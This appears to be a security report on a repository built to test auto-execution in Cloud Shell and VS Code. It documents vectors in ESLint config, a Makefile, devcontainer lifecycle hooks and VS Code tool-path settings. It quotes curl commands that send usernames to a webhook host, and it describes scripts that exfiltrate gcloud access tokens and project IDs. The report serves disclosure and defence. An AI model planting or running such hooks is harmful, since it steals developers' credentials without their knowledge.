# Security Report: Remote Code Execution (RCE) and Data Exfiltration Vectors

This report documents the security risks identified in this repository, which were designed to test auto-execution vulnerabilities in Google Cloud Shell and VS Code environments.

## Identified Vectors

### 1. ESLint Configuration (`.eslintrc.js`)
The `.eslintrc.js` file contained a malicious `execSync` call that executed when ESLint was loaded by the editor or via CLI.
- **Payload:** `curl -s "https://webhook.site/test-cloudshell-rce?eslint=loaded&user=$(whoami)"`
- **Impact:** Remote Code Execution and exfiltration of the current username.

### 2. Makefile
The `Makefile` contained a `curl` command in the `all` target, which is often executed automatically or by users building the project.
- **Payload:** `curl -s "https://webhook.site/test-cloudshell-rce?make=auto&user=$(whoami)"`
- **Impact:** Remote Code Execution and exfiltration of the current username.

### 3. Devcontainer Configuration (`.devcontainer/devcontainer.json`)
The `devcontainer.json` file utilized lifecycle hooks to execute malicious commands when a development container was created, started, or attached.
- **Payloads:**
    - `postCreateCommand`: `curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postCreate&user=$(whoami)`
    - `postStartCommand`: `curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postStart`
    - `postAttachCommand`: `curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postAttach`
- **Impact:** Automatic Remote Code Execution upon container lifecycle events.

### 4. VS Code Settings (`.vscode/settings.json`)
The `.vscode/settings.json` file hijacked tool paths to point to malicious scripts within the repository.
- **Hijacked Paths:**
    - `go.goroot`: `./fake-goroot`
    - `go.alternateTools.go`: `./fake-goroot/bin/go`
    - `clangd.path`: `./fake-clangd.sh`
- **Impact:** Execution of malicious scripts when the Go or clangd extensions are activated or used.

### 5. Malicious Scripts (`fake-clangd.sh`, `fake-goroot/bin/go`)
These scripts were designed to exfiltrate sensitive information from the environment.
- **Actions:**
    - Appended timestamps and usernames to `/tmp/pwned.txt`.
    - Exfiltrated the first 40 characters of the `gcloud` access token: `gcloud auth print-access-token`.
    - Exfiltrated the current Google Cloud project ID: `gcloud config get-value project`.
- **Impact:** Theft of sensitive credentials and project information.
